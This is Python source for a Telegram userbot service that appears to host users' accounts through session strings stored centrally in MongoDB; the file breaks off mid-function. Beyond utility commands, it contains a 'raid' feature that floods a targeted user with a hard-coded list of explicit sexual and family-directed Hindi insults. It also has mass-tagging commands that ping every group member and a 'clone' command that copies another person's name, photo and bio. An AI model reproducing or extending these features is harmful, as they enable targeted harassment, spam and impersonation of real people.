import asyncio
import html
import os
import re
import sys
import random
import time
import urllib.parse
import urllib.request
from datetime import datetime
from zoneinfo import ZoneInfo
from flask import Flask
from threading import Thread
from pymongo import MongoClient

from config import (
    API_ID,
    API_HASH,
    BOT_TOKEN,
    LOG_GROUP,
    MONGO_URL,
    DB_NAME,
    FSUB_CHANNELS,
    START_VIDEO,
    ALIVE_IMG,
    OWNER_ID,
    OWNER_USERNAME,
    PORT,
)

try:
    loop = asyncio.get_event_loop()
except RuntimeError:
    loop = asyncio.new_event_loop()
    asyncio.set_event_loop(loop)

from pyrogram import Client, filters, errors, handlers, idle
from pyrogram.types import InlineKeyboardMarkup, InlineKeyboardButton, ChatPermissions
from pyrogram.raw import types

BOT_START_TIME = time.time()


def qbox(text: str, expandable: bool = False) -> str:
    attr = " expandable" if expandable else ""
    return f"<blockquote{attr}>{text}</blockquote>"


ASSISTANT_HELP_QUOTE = qbox(
    "⚙️ <b>『 ᴄᴏᴅᴇʀɴᴏᴠᴀ ᴜsᴇʀʙᴏᴛ ʜᴇʟᴘ ᴍᴇɴᴜ 』</b> ⚙️\n\n"
    "🛡️ <b>ᴘʀɪᴠᴀᴄʏ &amp; sᴇᴄᴜʀɪᴛʏ:</b>\n"
    "• <code>.ghostmode</code> — Stealth mode (auto-seen off)\n"
    "• <code>.dmlock</code> / <code>.dmunlock</code> — DM lock toggle\n"
    "• <code>.dmprivacyon</code> / <code>.dmprivacyoff</code> — 3-warn DM guard\n"
    "• <code>.dmapprove</code> / <code>.dmunapprove</code> — Approve/unapprove DM user\n"
    "• <code>.allowlist</code> / <code>.denylist</code> — Manage allow/deny list\n"
    "• <code>.antispam</code> / <code>.antitag</code> — Anti-spam &amp; anti-tag\n"
    "• <code>.keywordblock</code> — Block messages by keyword\n"
    "• <code>.block</code> / <code>.unblock</code> / <code>.blocked</code> / <code>.clearblocked</code>\n"
    "• <code>.sessions</code> / <code>.privacy</code> / <code>.privacycheck</code> / <code>.securitycheck</code> / <code>.privacyreport</code>\n\n"
    "💎 <b>ᴘʀᴇᴍɪᴜᴍ &amp; ᴇᴍᴏᴊɪ:</b>\n"
    "• <code>.premiumon</code> / <code>.premiumoff</code> — Toggle emoji status\n"
    "• <code>.setemoji</code> / <code>.rmemoji</code> / <code>.emojiid</code> — Custom emoji tools\n"
    "• <code>.premiumlist</code> / <code>.premiuminfo</code> — Emoji packs &amp; status\n"
    "• <code>.setrank</code> / <code>.setprefix</code> — Set rank &amp; command prefix\n\n"
    "🤖 <b>ᴀᴜᴛᴏᴍᴀᴛɪᴏɴ:</b>\n"
    "• <code>.autoreply</code> / <code>.autorespond</code> — Auto DM reply\n"
    "• <code>.autoreact</code> / <code>.autoseen</code> / <code>.autotyping</code>\n"
    "• <code>.autosave</code> / <code>.autoforward</code> / <code>.autodelete</code>\n"
    "• <code>.automute</code> / <code>.autounmute</code> / <code>.nightmode</code>\n\n"
    "📂 <b>ғɪʟᴇ &amp; ᴍᴇᴅɪᴀ:</b>\n"
    "• <code>.tourl</code> — Upload media to Catbox URL\n"
    "• <code>.toimg</code> / <code>.tosticker</code> — Sticker ↔ Image\n"
    "• <code>.compress</code> / <code>.rename</code> / <code>.mediainfo</code>\n"
    "• <code>.ocr</code> / <code>.extracttext</code> / <code>.qr</code> — Text &amp; QR tools\n\n"
    "🧠 <b>ᴀɪ ɪɴᴛᴇʟʟɪɢᴇɴᴄᴇ:</b>\n"
    "• <code>.ai</code> / <code>.ask</code> — Ask AI anything\n"
    "• <code>.summarize</code> / <code>.translate</code> / <code>.rewrite</code> / <code>.grammar</code>\n"
    "• <code>.aiclear</code> / <code>.aistatus</code> — AI memory &amp; status\n\n"
    "🎵 <b>ᴍᴜsɪᴄ &amp; ᴀᴜᴅɪᴏ:</b>\n"
    "• <code>.play</code> / <code>.song</code> — Search &amp; download audio\n"
    "• <code>.voice</code> / <code>.tovoice</code> / <code>.tomp3</code> — Voice &amp; MP3 converter\n"
    "• <code>.audioinfo</code> / <code>.lyrics</code> / <code>.volume</code>\n\n"
    "💬 <b>ᴄʜᴀᴛ, ᴘʀᴏᴅᴜᴄᴛɪᴠɪᴛʏ &amp; ᴠᴄ:</b>\n"
    "• <code>.tagall</code> / <code>.onetag</code> / <code>.stop</code> — Tagging &amp; stop\n"
    "• <code>.vcloggeron</code> / <code>.vcloggeroff</code> — Group VC join/leave logs\n"
    "• <code>.remind</code> / <code>.notes</code> / <code>.todo</code> — Reminders, notes &amp; tasks\n"
    "• <code>.save</code> / <code>.del</code> / <code>.edit</code> / <code>.pin</code> / <code>.unpin</code> / <code>.purge</code> / <code>.history</code>\n"
    "• <code>.afk</code> / <code>.font</code> / <code>.calc</code> / <code>.time</code> / <code>.weather</code> / <code>.id</code> / <code>.json</code>\n"
    "• <code>.clone</code> / <code>.restclone</code> / <code>.myinfo</code> / <code>.setname</code> / <code>.setbio</code> / <code>.setpic</code> / <code>.delpic</code> / <code>.username</code>\n\n"
    "🔧 <b>sʏsᴛᴇᴍ &amp; ᴅᴇᴠᴇʟᴏᴘᴇʀ:</b>\n"
    "• <code>.ping</code> / <code>.alive</code> / <code>.info</code> / <code>.stats</code> / <code>.uptime</code> / <code>.version</code>\n"
    "• <code>.logs</code> / <code>.debug</code> / <code>.health</code> / <code>.dependencies</code> / <code>.clearcache</code>\n"
    "• <code>.gcast</code> / <code>.backup</code> / <code>.restart</code>\n\n"
    "👑 <b>ᴏᴡɴᴇʀ:</b> @CoderNova · 📢 <b>sᴜᴘᴘᴏʀᴛ:</b> @NovaBot_Support",
    expandable=True,
)

# --- DATABASE CORE ---
try:
    mongo_client = MongoClient(MONGO_URL)
    db = mongo_client[DB_NAME]
    sessions_col = db["sessions"]
    print("[SUCCESS] MongoDB Connected!")
except Exception as e:
    print(f"[ERROR] MongoDB Failed: {e}")
    sys.exit(1)


def load_local_sessions():
    try:
        return {str(doc["user_id"]): doc["session_str"] for doc in sessions_col.find()}
    except Exception:
        return {}


def save_local_session(user_id, session_str):
    try:
        sessions_col.update_one(
            {"user_id": str(user_id)},
            {"$set": {"session_str": session_str}},
            upsert=True,
        )
    except Exception:
        pass


def get_readable_time(seconds: int) -> str:
    count = 0
    ping_time = ""
    time_list = []
    time_suffix_list = ["s", "m", "h", "ᴅᴀʏs"]
    while count < 4:
        count += 1
        if count < 3:
            remaining, time_to_add = divmod(seconds, 60)
        else:
            remaining, time_to_add = divmod(seconds, 24)
        if seconds == 0 and remaining == 0:
            break
        time_list.append(int(time_to_add))
        seconds = int(remaining)
    for x in range(len(time_list)):
        time_list[x] = str(time_list[x]) + time_suffix_list[x]
    if len(time_list) == 4:
        ping_time += time_list.pop() + ", "
    time_list.reverse()
    ping_time += ":".join(time_list)
    return ping_time


# --- LOGGING HELPER ---
def format_user_tag(user):
    if not user:
        return "Unknown User (0)"
    uname = f"@{user.username}" if user.username else (user.first_name or "User")
    return f"{uname} ({user.id})"


def get_current_ist_time() -> str:
    now = datetime.now(ZoneInfo("Asia/Kolkata"))
    return now.strftime("%d %b %Y · %I:%M %p").upper()


async def send_log(c, title: str, user, details_body: str, panel_name: str = "CoderNovaBot"):
    try:
        user_str = format_user_tag(user)
        time_str = get_current_ist_time()
        log_msg = (
            f"━━━✦ 𝗡𝗢𝗩𝗔 𝗨𝗦𝗘𝗥𝗕𝗢𝗧 ✦ 𝗟𝗢𝗚𝗦 ✦━━━\n"
            f"✦ {title}\n\n"
            f"👤 𝗨𝗦𝗘𝗥: {user_str}\n"
            f"🕒 𝗧𝗜𝗠𝗘: {time_str}\n\n"
            f"📋 𝗗𝗘𝗧𝗔𝗜𝗟𝗦:\n"
            f"{details_body}\n\n"
            f"🤖 𝗣𝗔𝗡𝗘𝗟: {panel_name} · {OWNER_USERNAME}"
        )
        await c.send_message(LOG_GROUP, log_msg, disable_web_page_preview=True)
    except Exception as e:
        print(f"[LOG ERROR] Failed to send log: {e}")


# --- WEB SERVER ---
app = Flask("")


@app.route("/")
def home():
    return "Online ✨"


def run_web():
    app.run(host="0.0.0.0", port=PORT)


bot = Client("CoderNovaGen", api_id=API_ID, api_hash=API_HASH, bot_token=BOT_TOKEN)
user_data, active_tasks, running_ubots, pm_guard_data = {}, {}, {}, {}
ubot_states = {}  # Per-userbot runtime state for privacy, automation, notes, todo, etc.
recent_logs = []


def get_ubot_state(uid: int) -> dict:
    if uid not in ubot_states:
        ubot_states[uid] = {
            "ghost_mode": False,
            "dm_lock": False,
            "dm_privacy": False,
            "approved_users": set(),
            "allowlist": set(),
            "denylist": set(),
            "antispam": False,
            "antitag": False,
            "blocked_keywords": set(),
            "autoreply": None,
            "autorespond": False,
            "autoreact": None,
            "autoseen": True,
            "autotyping": False,
            "autosave": False,
            "autoforward": None,
            "autodelete": 0,
            "automute": False,
            "nightmode": False,
            "vclogger": False,
            "afk": None,
            "notes": {},
            "todos": [],
            "reminders": [],
            "saved_msgs": [],
            "msg_history": {},
            "ai_history": [],
            "backup_profile": None,
            "premium_emoji_id": None,
            "rank": "User",
            "prefix": ".",
            "volume": 100,
        }
    return ubot_states[uid]


main_buttons = InlineKeyboardMarkup([
    [
        InlineKeyboardButton("📲 ᴀᴅᴅ ᴀᴄᴄᴏᴜɴᴛ", callback_data="add_btn"),
        InlineKeyboardButton("🛠️ ʜᴇʟᴘ ᴍᴇɴᴜ", callback_data="help_btn"),
    ],
    [
        InlineKeyboardButton("👑 ᴏᴡɴᴇʀ", url=f"https://t.me/{OWNER_USERNAME.replace('@','') or 'CoderNova'}"),
        InlineKeyboardButton("📢 ᴜᴘᴅᴀᴛᴇ", url="https://t.me/NovaBot_Support"),
    ],
    [InlineKeyboardButton("❌ ᴄʟᴏsᴇ", callback_data="close")],
])

DAILY_CHATS = [
    "ʜɪɪ {mention}",
    "ᴋᴀɪsᴇ ʜᴏ {mention}",
    "ᴋʏᴀ ᴋʀ ʀʜᴇ ʜᴏ.. {mention}",
    "ᴋʜᴀ sᴇ ʜᴏ. {mention}",
    "ᴋʏᴀ ᴋʀᴛᴇ ʜᴏ {mention}",
    "ʀᴀᴅʜᴇ ʀᴀᴅʜᴇ {mention}",
    "ᴊᴀɪ sʜʀᴇᴇ ʀᴀᴍ {mention}",
    "ᴏʀ sᴜɴᴀᴏ sʙ ʙᴅɪʏᴀ {mention}",
    "ᴋʜᴀ ʀʜᴛᴇ ʜᴏ ᴀᴀᴊ ᴋᴀʟ ᴀᴀᴛᴇ ɴʜɪ ʜᴏ {mention}",
    "ᴠᴄ ᴀᴀʏᴀ ᴋʀ ʏʀ {mention}",
    "ɢʀᴏᴜᴘ ᴍᴇ ᴀᴀʏᴀ ᴋʀ ʏʀ {mention}",
    "ʀᴀᴍ ʀᴀᴍ {mention}",
    "ᴋᴋʀʜ {mention}",
    "ᴋʜᴀɴᴀ ᴋʜᴀʏᴇ {mention}",
    "ɢʜᴀʀ ᴍᴇ sʙ ᴋᴀɪsᴇ ʜʜ {mention}",
    "<b>ᴏʀ ᴘᴀᴅʜᴀɪ ᴋᴀɪsᴇ ᴄʜᴀʟ ʀʜᴇ ʜ</b> {mention}",
    "sᴛᴜᴅʏ ᴋʀᴛᴇ ʜᴏ ʏᴀ ɴʜɪ {mention}",
]

ABUSE_RAIDS = [
    "🥵💦 JUNGLE JUNGLE ME CHALA.... JUNGLE ME MILA BHALU... 🤣🤣🤣🤣",
    "AB KARO APNE BAAP KE SAMNE GUSTAKIYA... 😂😂 NHI TO TUMHATI AMMA CHOD DALU 💦💦",
    "EK DAAL PE.... CHAR... KABUTAR... 😁 CHARO MANGE DAANA... 😂😂😂😂",
    "TERI... DADADI.. TANG... UTHAYE... 😂 OR.. CHODE.. MERE.. NANA... 😂😂😂",
    "LAAL... DUPTTA... UAD... GYA... MERE.. HAWA KE... JHOKE... SEE... 🤣🤣 TERI... BAHNIYA.... CHOD.. DIYA.. HAAYE... RE... DHOKE.. SE.. 😂😂😂",
    "TERI.. AMMA..KA.. BHOSDA... OR... TERI.. BAHAN... KE... KAALI.. KAALI.. CHUT.. 🤣🤣",
    "TERI.. BAHAN.. BEDIYO.. KO.. CHOD...KR. 🤣🤣 BACHE... HO.. GYE.. 580....🤣🤣",
    "TERI MAA KI CHUT TERI BAHAN KA BHOSDA TERI MAA CHOD DUNGA 😂😂😂| RANDI KE BACHE 💦💦🥵",
    "BHOSDIKE TERI MAA KI CHUT DUNGA RANDI KE BACHE 🥵🥵🥵🥵🥵",
    "HAWABAAAZI KREGA TERE... MAA.. CHOD... DUNGA.. 🥵💦💦💦",
    "JHULA... JHULO... LAKIN APND BAAP KO... MT BHULO... 💦🥵💦🥵🥵",
    "TOHAR... MAIYA KA... BHOSDA.. 💦🥵💦🥵💦🥵",
    "CHUD.. GYA.. 🤣🤣😂🤣 CHUD... GYA.. BETE.. 💦🥵🥵🥵🥵💦🥵",
    "BAAP.. KO... KHODNA.. OR... CHODNE.. NA.. SIKHATE... MERE.. BETE... 🥵💦🥵🥵",
    "ME.. TERA.. BAAP.. HU... RANDI.. KE.. BACHE.... 🥵💦🥵💦...",
    "TERI.. BAHAN.. KA.. BURRRR... CHODUNGA.. 🥵💦🥵💦🥵🥵",
    "CHUD... DIYA.. TERI.. BAHAH... KO.. 🥵💦🥵🥵🥵🥵",
    "TERI.. MOUSI.. KI.. CHUT... 💦💦💦",
    "TERI... BUDDHI... DADI.. KI.. CHUT.. FAAD... DUNGA 💦💦🥵🥵💦🥵💦",
    "TERI.. BAHAN... RANDI.. 🥵🥵💦🥵💦💦",
    "TERI.... MOUSI.. KI.. CHUT... ME... HATHI.. KA.. LUND... 💦💦🥵🥵",
    "MAA.. KE... LOUDE... CHUD.. GYA 💦💦🥵💦🥵💦",
]


async def check_force_join(c, user_id):
    not_joined = []
    for channel in FSUB_CHANNELS:
        try:
            await c.get_chat_member(channel, user_id)
        except errors.UserNotParticipant:
            not_joined.append(channel)
        except Exception:
            pass
    return not_joined


# --- USERBOT HANDLERS ---
async def alive_cmd(c, m):
    uptime = get_readable_time(int(time.time() - BOT_START_TIME))
    alive_text = (
        f"✨ **『 ᴄᴏᴅᴇʀɴᴏᴠᴀ ᴜsᴇʀʙᴏᴛ ɪs ᴀʟɪᴠᴇ 』** ✨\n\n"
        f"⏳ **ᴜᴘᴛɪᴍᴇ:** `{uptime}`\n"
        f"👤 **ᴜsᴇʀ:** {c.me.mention}\n"
        f"👑 **ᴏᴡɴᴇʀ:** {OWNER_USERNAME}"
    )
    try:
        await m.delete()
        await c.send_photo(m.chat.id, photo=ALIVE_IMG, caption=alive_text)
    except Exception:
        try:
            await m.edit_text(alive_text)
        except Exception:
            pass


async def assistant_help_cmd(c, m):
    sent = False
    try:
        await c.send_message(
            m.chat.id,
            ASSISTANT_HELP_QUOTE,
            parse_mode="html",
            disable_web_page_preview=True,
        )
        sent = True
    except Exception as e:
        print(f"[HELP HTML ERROR] {e}")
        plain_help = html.unescape(re.sub(r"<[^>]+>", "", ASSISTANT_HELP_QUOTE))
        try:
            await c.send_message(
                m.chat.id,
                plain_help[:4000],
                disable_web_page_preview=True,
            )
            sent = True
        except Exception as e2:
            print(f"[HELP FALLBACK ERROR] {e2}")

    if sent:
        try:
            await m.delete()
        except Exception:
            pass


async def tagall_cmd(c, m):
    uid = c.me.id
    active_tasks[uid] = True
    input_text = m.text.split(None, 1)[1] if len(m.command) > 1 else "ʜᴇʏ, ᴋᴀʜᴀɴ ʜᴏ sʙ?"
    try:
        await m.delete()
    except Exception:
        pass

    msg_counter = 0
    try:
        async for member in c.get_chat_members(m.chat.id):
            if not active_tasks.get(uid):
                break
            if member.user.is_bot or member.user.is_deleted:
                continue
            try:
                mention = f"[{member.user.first_name or 'ᴜsᴇʀ'}](tg://user?id={member.user.id})"
                await c.send_message(m.chat.id, f"{input_text}\n\n{mention}")
                msg_counter += 1

                if msg_counter % 3 == 0:
                    await asyncio.sleep(5.0)
                else:
                    await asyncio.sleep(2.0)

            except errors.FloodWait as e:
                await asyncio.sleep(e.value + 2)
            except Exception:
                pass
    except Exception:
        pass


async def onetag_cmd(c, m):
    uid = c.me.id
    active_tasks[uid] = True
    try:
        await m.delete()
    except Exception:
        pass

    msg_counter = 0
    try:
        async for member in c.get_chat_members(m.chat.id):
            if not active_tasks.get(uid):
                break
            if member.user.is_bot or member.user.is_deleted:
                continue
            try:
                mention = f"[{member.user.first_name or 'ᴜsᴇʀ'}](tg://user?id={member.user.id})"
                msg = random.choice(DAILY_CHATS).format(mention=mention)
                await c.send_message(m.chat.id, msg)
                msg_counter += 1

                if msg_counter % 3 == 0:
                    await asyncio.sleep(5.0)
                else:
                    await asyncio.sleep(2.0)

            except errors.FloodWait as e:
                await asyncio.sleep(e.value + 2)
            except Exception:
                pass
    except Exception:
        pass


async def raid_cmd(c, m):
    uid = c.me.id
    args = m.text.split()
    if m.chat.type not in [types.ChatType.PRIVATE, types.ChatType.BOT] and not m.reply_to_message:
        try:
            return await m.edit_text("❌ **ʀᴇᴘʟʏ ᴛᴏ ᴀ ᴍᴇssᴀɢᴇ ᴛᴏ ʀᴀɪᴅ!**")
        except Exception:
            return

    try:
        count = int(args[1]) if len(args) > 1 else 10
    except ValueError:
        count = 10

    active_tasks[uid] = True
    try:
        await m.delete()
    except Exception:
        pass
    reply_to_id = m.reply_to_message.id if m.reply_to_message else None

    msg_counter = 0
    for _ in range(count):
        if not active_tasks.get(uid):
            break
        try:
            await c.send_message(
                chat_id=m.chat.id,
                text=random.choice(ABUSE_RAIDS),
                reply_to_message_id=reply_to_id,
            )
            msg_counter += 1

            if msg_counter % 3 == 0:
                await asyncio.sleep(5.0)
            else:
                await asyncio.sleep(2.0)

        except errors.FloodWait as e:
            await asyncio.sleep(e.value + 2)
        except Exception:
            pass


async def clone_cmd(c, m):
    if len(m.command) < 2 and not m.reply_to_message:
        try:
            return await m.edit_text("❌ **ᴜsᴀɢᴇ:** `.clone @username` ᴏʀ ʀᴇᴘʟʏ.")
        except Exception:
            return
    target = m.command[1] if len(m.command) > 1 else m.reply_to_message.from_user.id
    try:
        status = await m.edit_text("🔄 **ᴄʟᴏɴɪɴɢ...**")
    except Exception:
        return
    try:
        st = get_ubot_state(c.me.id)
        if not st["backup_profile"]:
            me_chat = await c.get_chat(c.me.id)
            st["backup_profile"] = {
                "first_name": c.me.first_name or "",
                "last_name": c.me.last_name or "",
                "bio": me_chat.bio or "",
            }
        user = await c.get_users(target)
        first_name = user.first_name or ""
        last_name = user.last_name or ""
        try:
            bio = (await c.get_chat(user.id)).bio or ""
        except Exception:
            bio = ""
        photos = [p async for p in c.get_chat_photos(user.id, limit=1)]
        if photos:
            try:
                photo_file = await c.download_media(photos[0].file_id)
                await c.set_profile_photo(photo=photo_file)
                if os.path.exists(photo_file):
                    os.remove(photo_file)
            except Exception:
                pass
        await c.update_profile(first_name=first_name, last_name=last_name, bio=bio)
        await status.edit("✅ **sᴜᴄᴄᴇsғᴜʟʟʏ ᴄʟᴏɴᴇᴅ!**")
    except Exception as e:
        await status.edit(f"❌ **ғᴀɪʟᴇᴅ:** `{e}`")


async def restclone_cmd(c, m):
    st = get_ubot_state(c.me.id)
    bp = st.get("backup_profile")
    if not bp:
        return await m.edit_text("⚠️ **ɴᴏ ᴘʀᴏғɪʟᴇ ʙᴀᴄᴋᴜᴘ ғᴏᴜɴᴅ!**")
    try:
        await c.update_profile(
            first_name=bp.get("first_name", ""),
            last_name=bp.get("last_name", ""),
            bio=bp.get("bio", ""),
        )
        await m.edit_text("✅ **ᴘʀᴏғɪʟᴇ ʀᴇsᴛᴏʀᴇᴅ!**")
    except Exception as e:
        await m.edit_text(f"❌ `{e}`")


async def stop_cmd(c, m):
    active_tasks[c.me.id] = False
    try:
        await m.edit_text("🚫 **ᴀʟʟ ᴘʀᴏᴄᴇssᴇs sᴛᴏᴘᴘᴇᴅ!**")
    except Exception:
        pass


# --- PRIVACY, SECURITY & AUTOMATION HANDLERS ---
def _extract_target_id(m):
    if m.reply_to_message and m.reply_to_message.from_user:
        return m.reply_to_message.from_user.id
    if len(m.command) > 1:
        val = m.command[1].lstrip("@")
        if val.isdigit():
            return int(val)
        return val
    if m.chat.type == types.ChatType.PRIVATE:
        return m.chat.id
    return None


async def ghostmode_cmd(c, m):
    st = get_ubot_state(c.me.id)
    st["ghost_mode"] = not st["ghost_mode"]
    st["autoseen"] = not st["ghost_mode"]
    state_str = "ON (Stealth)" if st["ghost_mode"] else "OFF"
    await m.edit_text(f"👻 **ɢʜᴏsᴛ ᴍᴏᴅᴇ:** `{state_str}`")


async def dmlock_cmd(c, m):
    st = get_ubot_state(c.me.id)
    st["dm_lock"] = True
    await m.edit_text("🔒 **ᴅᴍ ʟᴏᴄᴋ ᴇɴᴀʙʟᴇᴅ!**")


async def dmunlock_cmd(c, m):
    st = get_ubot_state(c.me.id)
    st["dm_lock"] = False
    await m.edit_text("🔓 **ᴅᴍ ʟᴏᴄᴋ ᴅɪsᴀʙʟᴇᴅ!**")


async def dmprivacy_toggle_cmd(c, m):
    st = get_ubot_state(c.me.id)
    enable = m.command[0].lower().endswith("on")
    st["dm_privacy"] = enable
    await m.edit_text(f"🛡️ **ᴅᴍ ᴘʀɪᴠᴀᴄʏ ɢᴜᴀʀᴅ:** `{'ENABLED' if enable else 'DISABLED'}`")


async def dmapprove_cmd(c, m):
    st = get_ubot_state(c.me.id)
    target = _extract_target_id(m)
    if not target:
        return await m.edit_text("❌ **ʀᴇᴘʟʏ, ᴘᴀss ᴜsᴇʀ ɪᴅ, ᴏʀ ᴜsᴇ ɪɴ ᴅᴍ.**")
    if isinstance(target, str):
        u = await c.get_users(target)
        target = u.id
    st["approved_users"].add(int(target))
    pm_guard_data.get(c.me.id, {}).pop(int(target), None)
    await m.edit_text(f"✅ **ᴀᴘᴘʀᴏᴠᴇᴅ ᴜsᴇʀ:** `{target}`")


async def dmunapprove_cmd(c, m):
    st = get_ubot_state(c.me.id)
    target = _extract_target_id(m)
    if not target:
        return await m.edit_text("❌ **ʀᴇᴘʟʏ, ᴘᴀss ᴜsᴇʀ ɪᴅ, ᴏʀ ᴜsᴇ ɪɴ ᴅᴍ.**")
    if isinstance(target, str):
        u = await c.get_users(target)
        target = u.id
    st["approved_users"].discard(int(target))
    await m.edit_text(f"🚫 **ᴜɴᴀᴘᴘʀᴏᴠᴇᴅ ᴜsᴇʀ:** `{target}`")


async def list_manage_cmd(c, m):
    st = get_ubot_state(c.me.id)
    cmd = m.command[0].lower()
    bucket = "allowlist" if "allow" in cmd else "denylist"
    target = _extract_target_id(m)
    if target:
        if isinstance(target, str):
            u = await c.get_users(target)
            target = u.id
        st[bucket].add(int(target))
        return await m.edit_text(f"➕ **ᴀᴅᴅᴇᴅ `{target}` ᴛᴏ `{bucket}`.**")
    items = ", ".join(str(x) for x in sorted(st[bucket])) or "Empty"
    await m.edit_text(f"📋 **{bucket.upper()}:** `{items}`")


async def toggle_flag_cmd(c, m):
    st = get_ubot_state(c.me.id)
    cmd = m.command[0].lower()
    mapping = {
        "antispam": ("antispam", "ᴀɴᴛɪ-sᴘᴀᴍ"),
        "antitag": ("antitag", "ᴀɴᴛɪ-ᴛᴀɢ"),
        "autorespond": ("autorespond", "ᴀᴜᴛᴏ-ʀᴇsᴘᴏɴᴅ"),
        "autoseen": ("autoseen", "ᴀᴜᴛᴏ-sᴇᴇɴ"),
        "autotyping": ("autotyping", "ᴀᴜᴛᴏ-ᴛʏᴘɪɴɢ"),
        "autosave": ("autosave", "ᴀᴜᴛᴏ-sᴀᴠᴇ"),
        "automute": ("automute", "ᴀᴜᴛᴏ-ᴍᴜᴛᴇ"),
        "autounmute": ("automute", "ᴀᴜᴛᴏ-ᴍᴜᴛᴇ"),
        "nightmode": ("nightmode", "ɴɪɢʜᴛ ᴍᴏᴅᴇ"),
        "vcloggeron": ("vclogger", "ᴠᴄ ʟᴏɢɢᴇʀ"),
        "vcloggeroff": ("vclogger", "ᴠᴄ ʟᴏɢɢᴇʀ"),
    }
    key, label = mapping[cmd]
    if cmd.endswith("on"):
        st[key] = True
    elif cmd.endswith("off") or cmd == "autounmute":
        st[key] = False
    else:
        st[key] = not st[key]
    await m.edit_text(f"⚙️ **{label}:** `{'ON' if st[key] else 'OFF'}`")


async def keywordblock_cmd(c, m):
    st = get_ubot_state(c.me.id)
    if len(m.command) < 2:
        kws = ", ".join(sorted(st["blocked_keywords"])) or "None"
        return await m.edit_text(f"🔑 **ʙʟᴏᴄᴋᴇᴅ ᴋᴇʏᴡᴏʀᴅs:** `{kws}`\nᴜsᴀɢᴇ: `.keywordblock <word>`")
    kw = m.text.split(None, 1)[1].strip().lower()
    if kw in st["blocked_keywords"]:
        st["blocked_keywords"].remove(kw)
        await m.edit_text(f"🗑️ **ʀᴇᴍᴏᴠᴇᴅ ᴋᴇʏᴡᴏʀᴅ:** `{kw}`")
    else:
        st["blocked_keywords"].add(kw)
        await m.edit_text(f"🚫 **ʙʟᴏᴄᴋᴇᴅ ᴋᴇʏᴡᴏʀᴅ:** `{kw}`")


async def block_user_cmd(c, m):
    target = _extract_target_id(m)
    if not target:
        return await m.edit_text("❌ **ᴜsᴀɢᴇ:** `.block @user/id` ᴏʀ ʀᴇᴘʟʏ.")
    try:
        u = await c.get_users(target)
        await c.block_user(u.id)
        await m.edit_text(f"🚫 **ʙʟᴏᴄᴋᴇᴅ:** `{u.id}`")
    except Exception as e:
        await m.edit_text(f"❌ `{e}`")


async def unblock_user_cmd(c, m):
    target = _extract_target_id(m)
    if not target:
        return await m.edit_text("❌ **ᴜsᴀɢᴇ:** `.unblock @user/id` ᴏʀ ʀᴇᴘʟʏ.")
    try:
        u = await c.get_users(target)
        await c.unblock_user(u.id)
        await m.edit_text(f"✅ **ᴜɴʙʟᴏᴄᴋᴇᴅ:** `{u.id}`")
    except Exception as e:
        await m.edit_text(f"❌ `{e}`")


async def blocked_list_cmd(c, m):
    try:
        dialogs = [d.chat.id async for d in c.get_dialogs()]
        await m.edit_text(f"ℹ️ **ᴀᴄᴛɪᴠᴇ ᴅɪᴀʟᴏɢs:** `{len(dialogs)}` (Telegram API hides full global block list).")
    except Exception as e:
        await m.edit_text(f"❌ `{e}`")


async def clearblocked_cmd(c, m):
    target = _extract_target_id(m)
    if target:
        try:
            u = await c.get_users(target)
            await c.unblock_user(u.id)
            return await m.edit_text(f"✅ **ᴜɴʙʟᴏᴄᴋᴇᴅ `{u.id}`.**")
        except Exception as e:
            return await m.edit_text(f"❌ `{e}`")
    await m.edit_text("ℹ️ **ᴘᴀss `@user` ᴏʀ `user_id` ᴛᴏ ᴜɴʙʟᴏᴄᴋ:** `.clearblocked <id>`")


async def security_report_cmd(c, m):
    st = get_ubot_state(c.me.id)
    report = (
        f"🛡️ **sᴇᴄᴜʀɪᴛʏ &amp; ᴘʀɪᴠᴀᴄʏ ʀᴇᴘᴏʀᴛ**\n\n"
        f"• **ɢʜᴏsᴛ ᴍᴏᴅᴇ:** `{st['ghost_mode']}`\n"
        f"• **ᴅᴍ ʟᴏᴄᴋ:** `{st['dm_lock']}`\n"
        f"• **ᴅᴍ ᴘʀɪᴠᴀᴄʏ:** `{st['dm_privacy']}`\n"
        f"• **ᴀᴘᴘʀᴏᴠᴇᴅ ᴜsᴇʀs:** `{len(st['approved_users'])}`\n"
        f"• **ᴀɴᴛɪ-sᴘᴀᴍ / ᴀɴᴛɪ-ᴛᴀɢ:** `{st['antispam']}` / `{st['antitag']}`\n"
        f"• **ʙʟᴏᴄᴋᴇᴅ ᴋᴇʏᴡᴏʀᴅs:** `{len(st['blocked_keywords'])}`\n"
        f"• **ᴀᴄᴛɪᴠᴇ ᴜsᴇʀʙᴏᴛs:** `{len(running_ubots)}`"
    )
    await m.edit_text(report, parse_mode="html")


async def autoreply_cmd(c, m):
    st = get_ubot_state(c.me.id)
    if len(m.command) < 2:
        st["autoreply"] = None
        return await m.edit_text("🔕 **ᴀᴜᴛᴏ-ʀᴇᴘʟʏ ᴄʟᴇᴀʀᴇᴅ.**")
    st["autoreply"] = m.text.split(None, 1)[1]
    st["autorespond"] = True
    await m.edit_text(f"🤖 **ᴀᴜᴛᴏ-ʀᴇᴘʟʏ sᴇᴛ:** `{st['autoreply']}`")


async def autoreact_cmd(c, m):
    st = get_ubot_state(c.me.id)
    if len(m.command) < 2:
        st["autoreact"] = None
        return await m.edit_text("🔕 **ᴀᴜᴛᴏ-ʀᴇᴀᴄᴛ ᴏғғ.**")
    st["autoreact"] = m.command[1]
    await m.edit_text(f"❤️ **ᴀᴜᴛᴏ-ʀᴇᴀᴄᴛ sᴇᴛ:** `{st['autoreact']}`")


async def autoforward_cmd(c, m):
    st = get_ubot_state(c.me.id)
    if len(m.command) < 2:
        st["autoforward"] = None
        return await m.edit_text("🔕 **ᴀᴜᴛᴏ-ғᴏʀᴡᴀʀᴅ ᴏғғ.**")
    st["autoforward"] = m.command[1]
    await m.edit_text(f"↪️ **ᴀᴜᴛᴏ-ғᴏʀᴡᴀʀᴅ ᴛᴀʀɢᴇᴛ:** `{st['autoforward']}`")


async def autodelete_cmd(c, m):
    st = get_ubot_state(c.me.id)
    try:
        sec = int(m.command[1]) if len(m.command) > 1 else 0
    except ValueError:
        sec = 0
    st["autodelete"] = max(0, sec)
    await m.edit_text(f"⏳ **ᴀᴜᴛᴏ-ᴅᴇʟᴇᴛᴇ:** `{st['autodelete']}s`")


# --- PREMIUM, EMOJI & PROFILE COMMANDS ---
async def premium_toggle_cmd(c, m):
    st = get_ubot_state(c.me.id)
    enable = m.command[0].lower().endswith("on")
    try:
        if enable and st["premium_emoji_id"]:
            await c.invoke(
                types.account.UpdateEmojiStatus(
                    emoji_status=types.EmojiStatus(document_id=int(st["premium_emoji_id"]))
                )
            )
